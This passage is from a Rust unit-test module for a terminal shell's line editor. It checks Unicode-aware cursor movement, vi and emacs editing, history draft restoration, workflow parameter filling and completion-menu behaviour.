        let (fragments, width) = history_panel_fragments("e\u{301}👍🏽x", &[1, 4], 4);
        assert_eq!(width, 4);
        assert_eq!(
            fragments,
            [
                ("e\u{301}".into(), true),
                ("👍🏽".into(), false),
                ("x".into(), true)
            ]
        );
    }

    #[test]
    fn wide_glyphs_skip_the_last_column_before_wrapping() {
        // Three written cells leave only one column for two-cell 中.
        let text = "x中abc";
        let first = input_geometry(2, 2, text, 1, "", 4);
        assert_eq!(
            (first.extra_rows, first.cursor_row, first.cursor_col),
            (2, 1, 0)
        );
        let last = input_geometry(2, 2, text, text.len(), "", 4);
        assert_eq!(
            (last.extra_rows, last.cursor_row, last.cursor_col),
            (2, 2, 1)
        );
        let ghost = input_geometry(2, 2, "x", 1, "中abc", 4);
        assert_eq!(
            (ghost.extra_rows, ghost.cursor_row, ghost.cursor_col),
            (2, 0, 3)
        );
        let multiline = input_geometry(2, 2, "x中abc\nx👍🏽", "x中abc\nx👍🏽".len(), "", 4);
        assert_eq!(
            (
                multiline.extra_rows,
                multiline.cursor_row,
                multiline.cursor_col
            ),
            (4, 4, 2)
        );
        assert_eq!(rows_consumed("> x\x1b[31m中\x1b[0mabc", 4), 2);
        let kana = input_geometry(2, 2, "xﾊﾟ", "xﾊﾟ".len(), "", 4);
        assert_eq!((kana.cursor_row, kana.cursor_col), (1, 1));
    }

    #[test]
    fn history_round_trip_restores_the_whole_draft_and_unicode_caret() {
        let directory = tempfile::tempdir().unwrap();
        let mut history = History::new_for_test(100, directory.path().join("history"));
        history.add("older command");
        for vi in [false, true] {
            history.reset_position();
            let mut editor = Editor::new();
            let mut state = ShellState::new(false);
            editor.buffer = "echo 中文\nprintf tail".into();
            editor.cursor = "echo 中".len();
            let draft = editor.buffer.clone();
            let caret = editor.cursor;
            editor.vi_mode = ViMode::Normal;
            for code in [KeyCode::Up, KeyCode::Down] {
                let event = KeyEvent::new(code, KeyModifiers::NONE);
                if vi {
                    editor
                        .handle_vi_key(event, &mut state, &mut history)
                        .unwrap();
                } else {
                    editor
                        .handle_emacs_key(event, &mut state, &mut history)
                        .unwrap();
                }
            }
            assert_eq!(editor.buffer, draft);
            assert_eq!(editor.cursor, caret);
            assert!(editor.history_draft.is_none());
        }
    }

    #[test]
    fn history_restores_an_empty_draft_after_multiple_steps() {
        let directory = tempfile::tempdir().unwrap();
        let mut history = History::new_for_test(100, directory.path().join("history"));
        history.add("older command");
        history.add("newer command");
        let mut editor = Editor::new();
        editor.previous_history(&mut history);
        editor.previous_history(&mut history);
        editor.next_history(&mut history);
        assert_eq!(editor.buffer, "newer command");
        editor.next_history(&mut history);
        assert_eq!(editor.buffer, "");
        assert_eq!(editor.cursor, 0);
        assert!(editor.history_draft.is_none());
    }

    #[test]
    fn history_down_without_traversal_or_after_restore_does_not_erase_input() {
        let directory = tempfile::tempdir().unwrap();
        let mut history = History::new_for_test(100, directory.path().join("history"));
        let mut editor = Editor::new();
        editor.buffer = "unfinished 中文".into();
        editor.cursor = 4;
        editor.next_history(&mut history);
        editor.previous_history(&mut history);
        editor.next_history(&mut history);
        assert_eq!(editor.buffer, "unfinished 中文");
        assert_eq!(editor.cursor, 4);
        history.add("old command");
        editor.previous_history(&mut history);
        editor.next_history(&mut history);
        editor.next_history(&mut history);
        assert_eq!(editor.buffer, "unfinished 中文");
        assert_eq!(editor.cursor, 4);
    }

    #[test]
    fn vi_editing_sequences_keep_utf8_cursor_invariants() {
        let keys = [
            KeyEvent::new(KeyCode::Esc, KeyModifiers::NONE),
            KeyEvent::new(KeyCode::Backspace, KeyModifiers::NONE),
            KeyEvent::new(KeyCode::Delete, KeyModifiers::NONE),
            KeyEvent::new(KeyCode::Char('X'), KeyModifiers::SHIFT),
            KeyEvent::new(KeyCode::Char('D'), KeyModifiers::SHIFT),
        ];
        let chars = [
            'h', 'l', 'j', 'k', 'w', 'b', 'e', 'd', 'c', 'r', 'x', 'i', 'a', 's', 'é', '中',
        ];
        for seed in 0..16u64 {
            let (_directory, mut editor, mut state, mut history) =
                vi_test_editor("甲乙\ne\u{301} 🦀\n\nlast", 0);
            let mut random = seed + 1;
            for step in 0..100 {
                random = random.wrapping_mul(6364136223846793005).wrapping_add(1);
                let choice = (random >> 32) as usize % (keys.len() + chars.len());
                let key = if choice < keys.len() {
                    keys[choice]
                } else {
                    KeyEvent::new(
                        KeyCode::Char(chars[choice - keys.len()]),
                        KeyModifiers::NONE,
                    )
                };
                editor.handle_vi_key(key, &mut state, &mut history).unwrap();
                assert!(
                    editor.cursor <= editor.buffer.len(),
                    "seed {seed}, step {step}"
                );
                assert!(
                    editor.buffer.is_char_boundary(editor.cursor),
                    "seed {seed}, step {step}"
                );
            }
        }
    }

    #[test]
    fn vi_word_motions_normalize_interior_carets() {
        for cluster in ["e\u{301}", "👩‍💻", "🇺🇸", " \u{301}"] {
            let mut editor = Editor::new();
            editor.buffer = format!("x {cluster} y");
            for offset in cluster.char_indices().map(|(offset, _)| offset).skip(1) {
                editor.cursor = 2 + offset;
                editor.vi_word_forward();
                assert_eq!(editor.cursor, 3 + cluster.len());
                editor.cursor = 2 + offset;
                editor.vi_word_backward();
                assert_eq!(editor.cursor, 2);
            }
        }
    }

    #[test]
    fn vi_word_motions_keep_combining_whitespace_clusters_atomic() {
        // A combining mark on a space is one non-whitespace cluster, as for e.
        let buffer = "a \u{301} b 👩‍💻 z";
        let (_directory, mut editor, mut state, mut history) = vi_test_editor(buffer, 0);
        for (key, expected) in [('w', 5), ('w', 7), ('b', 5), ('b', 0)] {
            editor
                .handle_vi_key(
                    KeyEvent::new(KeyCode::Char(key), KeyModifiers::NONE),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.cursor, expected, "{key}");
            assert_eq!(editor.cursor, editor.grapheme_start_at_cursor());
        }
        // Backward movement from the following word must not land on the mark.
        editor.cursor = 5;
        editor
            .handle_vi_key(
                KeyEvent::new(KeyCode::Char('b'), KeyModifiers::NONE),
                &mut state,
                &mut history,
            )
            .unwrap();
        editor
            .handle_vi_key(
                KeyEvent::new(KeyCode::Char('x'), KeyModifiers::NONE),
                &mut state,
                &mut history,
            )
            .unwrap();
        assert_eq!(editor.buffer, " \u{301} b 👩‍💻 z");
    }

    #[test]
    fn vi_end_motion_addresses_the_last_character_of_each_word() {
        let (_directory, mut editor, mut state, mut history) = vi_test_editor("echo 中文 🦀", 0);
        for expected in [3, 8, 12, 12] {
            editor
                .handle_vi_key(
                    KeyEvent::new(KeyCode::Char('e'), KeyModifiers::NONE),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.cursor, expected);
            assert!(editor.buffer.is_char_boundary(editor.cursor));
        }
        editor
            .handle_vi_key(
                KeyEvent::new(KeyCode::Char('x'), KeyModifiers::NONE),
                &mut state,
                &mut history,
            )
            .unwrap();
        assert_eq!(editor.buffer, "echo 中文 ");
        assert_eq!(editor.cursor, 11);
    }

    #[test]
    fn vi_end_motion_reaches_trailing_whitespace_when_no_word_remains() {
        for (buffer, start, expected) in [("echo   ", 3, 6), ("echo  \n\n", 3, 7), ("   ", 0, 2)] {
            let (_directory, mut editor, mut state, mut history) = vi_test_editor(buffer, start);
            editor
                .handle_vi_key(
                    KeyEvent::new(KeyCode::Char('e'), KeyModifiers::NONE),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.cursor, expected, "{buffer:?}");
            assert!(editor.buffer.is_char_boundary(editor.cursor));
        }
    }

    #[test]
    fn vi_normal_mode_deletions_keep_a_character_cursor_for_multibyte_text() {
        let (_directory, mut editor, mut state, mut history) = vi_test_editor("甲乙", 3);
        for expected in ["甲", ""] {
            editor
                .handle_vi_key(
                    KeyEvent::new(KeyCode::Char('x'), KeyModifiers::NONE),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer, expected);
            assert_eq!(editor.cursor, 0);
            assert!(editor.buffer.is_char_boundary(editor.cursor));
        }
    }

    #[test]
    fn vi_horizontal_motion_and_character_edits_do_not_cross_newlines() {
        let (_directory, mut editor, mut state, mut history) = vi_test_editor("甲\n\n乙", 4);
        for (code, modifiers) in [
            (KeyCode::Left, KeyModifiers::NONE),
            (KeyCode::Right, KeyModifiers::NONE),
            (KeyCode::Char('x'), KeyModifiers::NONE),
            (KeyCode::Char('X'), KeyModifiers::SHIFT),
            (KeyCode::Char('r'), KeyModifiers::NONE),
            (KeyCode::Char('z'), KeyModifiers::NONE),
        ] {
            editor
                .handle_vi_key(KeyEvent::new(code, modifiers), &mut state, &mut history)
                .unwrap();
            assert_eq!(editor.buffer, "甲\n\n乙");
            assert_eq!(editor.cursor, 4);
        }

        editor.cursor = 5;
        editor.vi_mode = ViMode::Insert;
        editor
            .handle_vi_key(
                KeyEvent::new(KeyCode::Esc, KeyModifiers::NONE),
                &mut state,
                &mut history,
            )
            .unwrap();
        assert_eq!(
            editor.cursor, 5,
            "Escape at a line start must stay on that line"
        );
    }

    #[test]
    fn vi_delete_line_leaves_a_valid_cursor_on_the_surviving_line() {
        for (buffer, cursor, expected, expected_cursor) in [
            ("甲\n乙", 4, "甲", 0),
            ("甲\n乙\n", 4, "甲\n", 0),
            ("甲\n乙", 0, "乙", 0),
            ("甲", 0, "", 0),
        ] {
            let (_directory, mut editor, mut state, mut history) = vi_test_editor(buffer, cursor);
            for _ in 0..2 {
                editor
                    .handle_vi_key(
                        KeyEvent::new(KeyCode::Char('d'), KeyModifiers::NONE),
                        &mut state,
                        &mut history,
                    )
                    .unwrap();
            }
            assert_eq!(editor.buffer, expected);
            assert_eq!(editor.cursor, expected_cursor);
            assert!(editor.buffer.is_char_boundary(editor.cursor));
        }
    }

    #[test]
    fn vi_append_and_substitute_on_empty_lines_preserve_the_line_break() {
        for command in ['a', 's'] {
            let (_directory, mut editor, mut state, mut history) = vi_test_editor("甲\n\n乙", 4);
            editor
                .handle_vi_key(
                    KeyEvent::new(KeyCode::Char(command), KeyModifiers::NONE),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer, "甲\n\n乙");
            assert_eq!(editor.cursor, 4);
            assert_eq!(editor.vi_mode, ViMode::Insert);
        }
    }

    fn test_workflow(
        command: &str,
        parameters: Vec<workflows::WorkflowParam>,
    ) -> workflows::Workflow {
        workflows::Workflow {
            name: "test-workflow".into(),
            description: "exercise workflow editing".into(),
            command: command.into(),
            parameters,
            tags: Vec::new(),
        }
    }

    fn workflow_mode_with(
        workflow: workflows::Workflow,
        buffer: &str,
        cursor: usize,
        suggestion: Option<&str>,
    ) -> WorkflowMode {
        WorkflowMode {
            query: String::new(),
            results: vec![workflow],
            selected: 0,
            original_input: WorkflowInputSnapshot {
                buffer: buffer.into(),
                cursor,
                suggestion: suggestion.map(str::to_string),
            },
            session: None,
            suggestion_selected: None,
        }
    }

    fn menu_of(texts: &[&str], word: &str) -> CompletionMenu {
        let completions: Vec<_> = texts
            .iter()
            .map(|text| Completion {
                text: (*text).to_string(),
                display: (*text).to_string(),
                description: None,
                kind: CompletionKind::Subcommand,
                is_dir: false,
            })
            .collect();
        let common = common_prefix(&completions);
        CompletionMenu::new(completions, 4, word.to_string(), common)
    }

    #[test]
    fn workflow_search_scroll_always_keeps_the_selection_visible() {
        assert_eq!(centered_scroll_offset(0, 20, 5), 0);
        assert_eq!(centered_scroll_offset(9, 20, 5), 7);
        assert_eq!(centered_scroll_offset(19, 20, 5), 15);
        assert_eq!(centered_scroll_offset(99, 20, 5), 15);
        assert_eq!(centered_scroll_offset(0, 0, 0), 0);
    }

    #[test]
    fn parameterless_workflow_only_inserts_its_command() {
        let mut editor = Editor::new();
        editor.buffer = "keep me".into();
        editor.cursor = editor.buffer.len();
        editor.workflow_mode = Some(workflow_mode_with(
            test_workflow("git status", Vec::new()),
            &editor.buffer,
            editor.cursor,
            None,
        ));
        let state = ShellState::new(false);

        let action = editor
            .handle_workflow_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE), &state)
            .unwrap();

        assert!(
            matches!(action, KeyAction::Continue),
            "selection never submits"
        );
        assert_eq!(editor.buffer, "git status");
        assert_eq!(editor.cursor, editor.buffer.len());
        assert!(editor.workflow_mode.is_none());
    }

    #[test]
    fn workflow_parameters_edit_traverse_suggestions_and_finish_in_the_buffer() {
        let parameter = workflows::WorkflowParam {
            name: "target".into(),
            description: Some("where to deploy".into()),
            default: None,
            suggestions: vec!["staging".into(), "production".into()],
        };
        let mut editor = Editor::new();
        editor.buffer = "original".into();
        editor.cursor = editor.buffer.len();
        editor.workflow_mode = Some(workflow_mode_with(
            test_workflow("deploy {{target}}", vec![parameter]),
            &editor.buffer,
            editor.cursor,
            None,
        ));
        let state = ShellState::new(false);

        editor
            .handle_workflow_search_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE), &state);
        assert_eq!(
            editor.buffer, "original",
            "filling does not mutate the line"
        );
        assert!(editor
            .workflow_mode
            .as_ref()
            .and_then(|mode| mode.session.as_ref())
            .is_some());

        editor.handle_workflow_parameter_key(KeyEvent::new(KeyCode::Char('x'), KeyModifiers::NONE));
        assert_eq!(
            editor
                .workflow_mode
                .as_ref()
                .unwrap()
                .session
                .as_ref()
                .unwrap()
                .current_value(),
            Some("x")
        );
        editor.handle_workflow_parameter_key(KeyEvent::new(KeyCode::Tab, KeyModifiers::NONE));
        assert_eq!(
            editor
                .workflow_mode
                .as_ref()
                .unwrap()
                .session
                .as_ref()
                .unwrap()
                .current_value(),
            Some("staging")
        );
        editor.handle_workflow_parameter_key(KeyEvent::new(KeyCode::Down, KeyModifiers::NONE));
        editor.handle_workflow_parameter_key(KeyEvent::new(KeyCode::Up, KeyModifiers::NONE));
        assert_eq!(
            editor
                .workflow_mode
                .as_ref()
                .unwrap()
                .session
                .as_ref()
                .unwrap()
                .current_value(),
            Some("staging")
        );
        editor.handle_workflow_parameter_key(KeyEvent::new(KeyCode::Backspace, KeyModifiers::NONE));
        editor
            .handle_workflow_parameter_key(KeyEvent::new(KeyCode::Char('!'), KeyModifiers::SHIFT));
        editor.handle_workflow_parameter_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));

        assert_eq!(editor.buffer, "deploy stagin!");
        assert_eq!(editor.cursor, editor.buffer.len());
        assert!(editor.workflow_mode.is_none());
    }

    #[test]
    fn workflow_completion_failure_keeps_the_last_parameter_editable() {
        let parameter = workflows::WorkflowParam {
            name: "value".into(),
            description: None,
            default: None,
            suggestions: Vec::new(),
        };
        let mut editor = Editor::new();
        editor.buffer = "original".into();
        editor.cursor = editor.buffer.len();
        editor.workflow_mode = Some(workflow_mode_with(
            test_workflow(&"{{value}}".repeat(7_000), vec![parameter]),
            &editor.buffer,
            editor.cursor,
            None,
        ));
        let state = ShellState::new(false);
        editor
            .handle_workflow_search_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE), &state);
        editor.handle_workflow_paste(&"x".repeat(200), &state);

        editor.handle_workflow_parameter_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));

        let session = editor
            .workflow_mode
            .as_ref()
            .and_then(|mode| mode.session.as_ref())
            .expect("failed render keeps the workflow session open");
        assert_eq!(session.current_index(), 0);
        assert_eq!(session.current_value().unwrap().len(), 200);
        assert!(editor.ai_error.is_some());

        editor.handle_workflow_parameter_key(KeyEvent::new(KeyCode::Backspace, KeyModifiers::NONE));
        assert_eq!(
            editor
                .workflow_mode
                .as_ref()
                .unwrap()
                .session
                .as_ref()
                .unwrap()
                .current_value()
                .unwrap()
                .len(),
            199
        );
    }

    #[test]
    fn workflow_modal_preserves_interrupt_and_eof_actions() {
        let mut editor = Editor::new();
        editor.buffer = "echo keep".into();
        editor.cursor = editor.buffer.len();
        editor.workflow_mode = Some(workflow_mode_with(
            test_workflow("git status", Vec::new()),
            &editor.buffer,
            editor.cursor,
            None,
        ));
        let state = ShellState::new(false);

        let action = editor
            .handle_workflow_key(
                KeyEvent::new(KeyCode::Char('c'), KeyModifiers::CONTROL),
                &state,
            )
            .unwrap();
        assert!(matches!(action, KeyAction::Interrupt));
        assert_eq!(editor.buffer, "echo keep");
        assert!(editor.workflow_mode.is_none());

        editor.workflow_mode = Some(workflow_mode_with(
            test_workflow("git status", Vec::new()),
            &editor.buffer,
            editor.cursor,
            None,
        ));
        let action = editor
            .handle_workflow_key(
                KeyEvent::new(KeyCode::Char('d'), KeyModifiers::CONTROL),
                &state,
            )
            .unwrap();
        assert!(matches!(action, KeyAction::Eof));
        assert_eq!(editor.buffer, "echo keep");
        assert!(editor.workflow_mode.is_none());
    }

    #[test]
    fn workflow_search_query_budget_includes_the_full_header() {
        let progress = "[4096/4096] ";
        let marker = "❯ ";
        let width = 32;
        let remaining = panel_remaining_width(width, &[" WORKFLOWS ", progress, marker]);
        let (query, query_width) = history_panel_text(&"雪".repeat(100), remaining);

        assert!(
            display_width(" WORKFLOWS ")
                + display_width(progress)
                + display_width(marker)
                + query_width
                <= width as usize
        );
        assert!(query.ends_with('…'));
    }

    #[test]
    fn escape_from_parameter_filling_restores_the_exact_input_snapshot() {
        let parameter = workflows::WorkflowParam {
            name: "value".into(),
            description: None,
            default: Some("default".into()),
            suggestions: Vec::new(),
        };
        let mut editor = Editor::new();
        editor.buffer = "echo keep".into();
        editor.cursor = 4;
        editor.suggestion = Some(" this ghost".into());
        editor.workflow_mode = Some(workflow_mode_with(
            test_workflow("echo {{value}}", vec![parameter]),
            &editor.buffer,
            editor.cursor,
            editor.suggestion.as_deref(),
        ));
        let state = ShellState::new(false);
        editor
            .handle_workflow_search_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE), &state);
        editor.handle_workflow_parameter_key(KeyEvent::new(KeyCode::Char('x'), KeyModifiers::NONE));

        editor
            .handle_workflow_key(KeyEvent::new(KeyCode::Esc, KeyModifiers::NONE), &state)
            .unwrap();

        assert_eq!(editor.buffer, "echo keep");
        assert_eq!(editor.cursor, 4);
        assert_eq!(editor.suggestion.as_deref(), Some(" this ghost"));
        assert!(editor.workflow_mode.is_none());
    }

    #[test]
    fn post_key_suggestion_refresh_is_skipped_after_workflow_escape() {
        let mut editor = Editor::new();
        editor.buffer = "echo keep".into();
        editor.cursor = editor.buffer.len();
        editor.suggestion = Some(" --ai-only-ghost".into());
        editor.workflow_mode = Some(workflow_mode_with(
            test_workflow("git status", Vec::new()),
            &editor.buffer,
            editor.cursor,
            editor.suggestion.as_deref(),
        ));
        let state = ShellState::new(false);
        let history = History::new(10);
        let cancelling_workflow = editor.workflow_mode.is_some();

        editor
            .handle_workflow_key(KeyEvent::new(KeyCode::Esc, KeyModifiers::NONE), &state)
            .unwrap();
        if !cancelling_workflow {
            editor.update_suggestion(&history, &state);
        }

        assert_eq!(editor.buffer, "echo keep");
        assert_eq!(editor.suggestion.as_deref(), Some(" --ai-only-ghost"));
    }

    #[test]
    fn cuts_and_yanks_work_on_typed_text_under_the_completion_preview() {
        use crate::environment::EditingMode;
        let ctrl = |ch| KeyEvent::new(KeyCode::Char(ch), KeyModifiers::CONTROL);
        let alt = |code| KeyEvent::new(code, KeyModifiers::ALT);
        for mode in [EditingMode::Emacs, EditingMode::Vi] {
            let (_dir, mut editor, mut state, mut history) = vi_test_editor("", 0);
            state.editing_mode = mode;
            editor.vi_mode = ViMode::Insert;
            for (key, before, after, cut) in [
                (ctrl('u'), "", " tail end", "git ch"),
                (ctrl('k'), "git ch", "", " tail end"),
                (ctrl('w'), "git ", " tail end", "ch"),
                (alt(KeyCode::Char('\\')), "git ch", "tail end", "雪"),
                (alt(KeyCode::Backspace), "git ", " tail end", "ch"),
                (alt(KeyCode::Char('d')), "git ch", " end", " tail"),
                (ctrl('y'), "git ch雪", " tail end", "雪"),
            ] {
                editor.buffer = "git checkout tail end".into();
                editor.cursor = "git checkout".len();
                editor.completion_menu = Some(menu_of(&["checkout", "cherry-pick"], "ch"));
                editor.kills.add("雪", false, false);
                editor.last_was_kill = false;
                editor.handle_key(key, &mut state, &mut history).unwrap();
                assert!(editor.completion_menu.is_none());
                assert_eq!(
                    editor.buffer.split_at(editor.cursor),
                    (before, after),
                    "{key:?}"
                );
                assert_eq!(editor.kills.current(), Some(cut), "{key:?}");
            }
        }
    }

    #[test]
    fn ctrl_h_erases_the_query_or_typed_prefix_and_respects_vi_normal_mode() {
        use crate::environment::EditingMode;
        let erase = KeyEvent::new(KeyCode::Char('h'), KeyModifiers::CONTROL);
        let (_dir, mut editor, mut state, mut history) = vi_test_editor("draft", 2);
        state.editing_mode = EditingMode::Vi;
        editor.handle_key(erase, &mut state, &mut history).unwrap();
        assert_eq!(editor.buffer, "draft");
        assert_eq!(editor.cursor, 2);

        for (mode, search) in [
            (EditingMode::Vi, KeyCode::Char('/').into()),
            (
                EditingMode::Emacs,
                KeyEvent::new(KeyCode::Char('r'), KeyModifiers::CONTROL),
            ),
        ] {
            state.editing_mode = mode;
            editor.handle_key(search, &mut state, &mut history).unwrap();
            editor.search_mode.as_mut().unwrap().paste("a👍🏽", &history);
            editor.handle_key(erase, &mut state, &mut history).unwrap();
            assert_eq!(editor.search_mode.take().unwrap().query, "a");
            assert_eq!(editor.buffer, "draft");
        }

        editor.vi_mode = ViMode::Insert;
        editor.buffer = "git checkout".into();
        editor.cursor = editor.buffer.len();
        editor.completion_menu = Some(menu_of(&["checkout", "cherry-pick"], "ch"));
        editor.handle_key(erase, &mut state, &mut history).unwrap();
        assert_eq!(editor.completion_menu.as_ref().unwrap().original_word, "c");
        editor.cancel_completion();
        assert_eq!(editor.buffer, "git c");
    }

    #[test]
    fn typing_narrows_the_open_menu_instead_of_closing_it() {
        let mut editor = Editor::new();
        editor.buffer = "git checkout".to_string();
        editor.cursor = editor.buffer.len();
        editor.completion_menu = Some(menu_of(&["checkout", "cherry-pick", "commit"], "c"));

        // `h` narrows to the two candidates containing it after the `c`.
        editor.narrow_completion_menu(KeyCode::Char('h'));
        let menu = editor.completion_menu.as_ref().expect("menu stays open");
        assert_eq!(menu.original_word, "ch");
        assert_eq!(menu.matches.len(), 2);
        assert_eq!(menu.selected, 0);
        // The line shows what accepting the first survivor would give.
        assert_eq!(editor.buffer, "git checkout");

        // Backspace widens it again.
        editor.narrow_completion_menu(KeyCode::Backspace);
        let menu = editor.completion_menu.as_ref().unwrap();
        assert_eq!(menu.original_word, "c");
        assert_eq!(menu.matches, [0, 1, 2]);
        editor.narrow_completion_menu(KeyCode::Char('m'));
        assert_eq!(editor.buffer, "git commit");
        editor.narrow_completion_menu(KeyCode::Backspace);
        editor.narrow_completion_menu(KeyCode::Backspace);
        assert_eq!(editor.completion_menu.as_ref().unwrap().matches, [0, 1, 2]);
    }

    #[test]
    fn menu_filter_agrees_with_highlights_after_erasing_a_shared_prefix() {
        // Distinct emoji share leading UTF-8 bytes beyond the real prefix.
        let emoji = menu_of(&["雪_🦀", "雪_🦂"], "雪_");
        assert_eq!(emoji.common_prefix, "雪_");
        let mut menu = menu_of(&["雪_Doc9", "雪_da10", "雪_İdea"], "雪_");
        for word in [
            "雪_D", "雪_D0", "雪_D", "雪_", "雪_i", "雪_", "雪", "雪D", "雪D9",
        ] {
            let widen = !word.starts_with(&menu.original_word);
            menu.original_word = word.into();
            menu.refilter(widen);
            let expected: Vec<_> = menu
                .completions
                .iter()
                .enumerate()
                .filter(|(_, c)| !completer::match_positions(&c.text, word).is_empty())
                .map(|(i, _)| i)
                .collect();
            assert_eq!(menu.matches, expected, "{word}");
        }
    }

    #[test]
    fn mixed_completion_kinds_keep_highlight_preview_and_acceptance_together() {
        let mut editor = Editor::new();
        let mut menu = menu_of(&["first", "second", "third"], "");
        menu.word_start = 0;
        menu.completions[0].kind = CompletionKind::Command;
        menu.completions[1].kind = CompletionKind::File;
        menu.completions[2].kind = CompletionKind::Builtin;
        editor.completion_menu = Some(menu);

        for (step, marker, name) in [(0, "C", "first"), (1, ".", "second"), (1, "B", "third")] {
            editor.step_completion_menu(step);
            assert_eq!(editor.buffer, name);
            let menu = editor.completion_menu.as_ref().unwrap();
            let mut out = Vec::new();
            assert_eq!(menu.render(&mut out, 80, 8).unwrap(), 3);
            let painted = String::from_utf8(out).unwrap();
            assert!(
                painted.contains(&format!("▸ {marker} {name}")),
                "{painted:?}"
            );
            assert!(painted.find("first").unwrap() < painted.find("second").unwrap());
            assert!(painted.find("second").unwrap() < painted.find("third").unwrap());
        }
        let mut state = ShellState::new(false);
        let dir = tempfile::tempdir().unwrap();
        let mut history = History::new_for_test(0, dir.path().join("history"));
        editor.handle_enter(&mut state, &mut history, false);
        assert_eq!(editor.buffer, "third ");
    }

    #[test]
    fn completion_rows_fit_narrow_windows_and_keep_the_selected_item_visible() {
        let mut menu = menu_of(&["first", "second", "third", "雪👍🏽e\u{301}雪ﾊﾟ", "last"], "");
        menu.selected = 3;
        for height in [1, 2, 3, 4, 5, 8, 24] {
            for width in [1, 2, 4, 8, 13, 30, 80] {
                let mut out = Vec::new();
                let rows = menu.render(&mut out, width, height).unwrap();
                assert!(rows < height);
                if height >= 3 {
                    assert!(height - rows >= 2, "text above a wrapped caret must fit");
                }
                let painted = String::from_utf8(out).unwrap();
                assert_eq!(rows_consumed(&painted, width), rows, "{painted:?}");
                if width > 1 && height > 1 {
                    assert!(painted.contains('▸'), "{painted:?}");
                }
            }
        }
    }

    #[test]
    fn a_completion_in_the_middle_of_a_long_draft_keeps_the_caret_above_the_menu() {
        let mut state = ShellState::new(false);
        for height in [1, 2, 3, 4, 5, 8, 24] {
            let mut editor = Editor::new();
            editor.terminal_width = 12;
            editor.terminal_height = height;
            editor.buffer = format!("git ch {}TAIL", "雪👍🏽".repeat(90));
            editor.cursor = 6;
            editor.completion_menu = Some(menu_of(
                &["checkout", "cherry-pick", "choice", "change", "check"],
                "ch",
            ));
            editor.step_completion_menu(1);
            let mut out = Vec::new();
            editor
                .repaint_with_options(&mut state, false, false, &mut out)
                .unwrap();
            assert!(row_visible(
                editor.last_cursor_row,
                editor.last_rendered_lines,
                height
            ));
            let painted = String::from_utf8(out).unwrap();
            assert!(!painted.contains("TAIL"));
            if height > 1 {
                assert!(painted.contains('▸'));
            }
            editor.cancel_completion();
            assert_eq!(editor.buffer, format!("git ch {}TAIL", "雪👍🏽".repeat(90)));
            assert_eq!(editor.cursor, 6);
        }
    }

    #[test]
    fn narrowing_past_every_candidate_closes_the_menu_and_keeps_the_word() {
        let mut editor = Editor::new();
        editor.buffer = "git che".to_string();
        editor.cursor = editor.buffer.len();
        editor.completion_menu = Some(menu_of(&["checkout", "cherry-pick"], "che"));

        // A character no candidate has: the word has moved past the list.
        editor.narrow_completion_menu(KeyCode::Char('z'));
        assert!(editor.completion_menu.is_none(), "the menu closes");
        assert_eq!(editor.buffer, "git chez", "the typed word stays");
        assert_eq!(editor.cursor, editor.buffer.len());
    }

    #[test]
    fn backspacing_an_empty_word_closes_the_menu() {
        let mut editor = Editor::new();
        editor.buffer = "git add".to_string();
        editor.cursor = editor.buffer.len();
        editor.completion_menu = Some(menu_of(&["add", "commit"], ""));

        editor.narrow_completion_menu(KeyCode::Backspace);
        assert!(editor.completion_menu.is_none());
        assert_eq!(editor.buffer, "git ");
        assert_eq!(editor.cursor, editor.buffer.len());
    }

    #[test]
    fn partial_ghost_acceptance_keeps_decorated_delimiters_whole() {
        let (_dir, mut editor, mut state, mut history) = vi_test_editor("cd ", 3);
        editor.suggestion = Some("中文/\u{301}dir/end".into());
        editor
            .handle_emacs_key(
                KeyEvent::new(KeyCode::Right, KeyModifiers::ALT),
                &mut state,
                &mut history,
            )
            .unwrap();
        assert_eq!(editor.buffer, "cd 中文/\u{301}");
        assert_eq!(editor.suggestion.as_deref(), Some("dir/end"));
        editor.accept_suggestion_word();
        assert_eq!(editor.buffer, "cd 中文/\u{301}dir");
        assert_eq!(editor.cursor, editor.buffer.len());
        assert_eq!(editor.suggestion.as_deref(), Some("/end"));
    }

    #[test]
    fn a_ghost_suggestion_can_be_taken_one_word_at_a_time() {
        let mut editor = Editor::new();
        editor.buffer = "git push".to_string();
        editor.cursor = editor.buffer.len();
        editor.suggestion = Some(" origin main".to_string());

        editor.accept_suggestion_word();
        assert_eq!(editor.buffer, "git push origin");
        assert_eq!(editor.cursor, editor.buffer.len());
        assert_eq!(editor.suggestion.as_deref(), Some(" main"));

        editor.accept_suggestion_word();
        assert_eq!(editor.buffer, "git push origin main");
        assert_eq!(editor.suggestion, None, "nothing is left to take");

        // Taking from nothing is harmless.
        editor.accept_suggestion_word();
        assert_eq!(editor.buffer, "git push origin main");
    }

    #[test]
    fn taking_a_ghost_path_arrives_one_directory_at_a_time() {
        let mut editor = Editor::new();
        editor.buffer = "cd /home".to_string();
        editor.cursor = editor.buffer.len();
        editor.suggestion = Some("/user/projects/jsh".to_string());

        editor.accept_suggestion_word();
        assert_eq!(editor.buffer, "cd /home/user");
        assert_eq!(editor.suggestion.as_deref(), Some("/projects/jsh"));

        editor.accept_suggestion_word();
        assert_eq!(editor.buffer, "cd /home/user/projects");
    }

    #[test]
    fn menu_selection_wraps_and_rewrites_the_word_in_both_directions() {
        let mut editor = Editor::new();
        editor.buffer = "git pu".to_string();
        editor.cursor = editor.buffer.len();
        editor.completion_menu = Some(menu_of(&["push", "pull"], "pu"));

        editor.step_completion_menu(1);
        assert_eq!(editor.buffer, "git pull");
        assert_eq!(editor.cursor, editor.buffer.len());

        // Forward from the last entry wraps to the first.
        editor.step_completion_menu(1);
        assert_eq!(editor.buffer, "git push");

        // Backwards from the first wraps to the last, which is what makes
        // Shift-Tab and Up usable on the very first candidate.
        editor.step_completion_menu(-1);
        assert_eq!(editor.buffer, "git pull");
        assert_eq!(editor.completion_menu.as_ref().unwrap().selected, 1);
    }

    #[test]
    fn stepping_an_absent_or_empty_menu_is_harmless() {
        let mut editor = Editor::new();
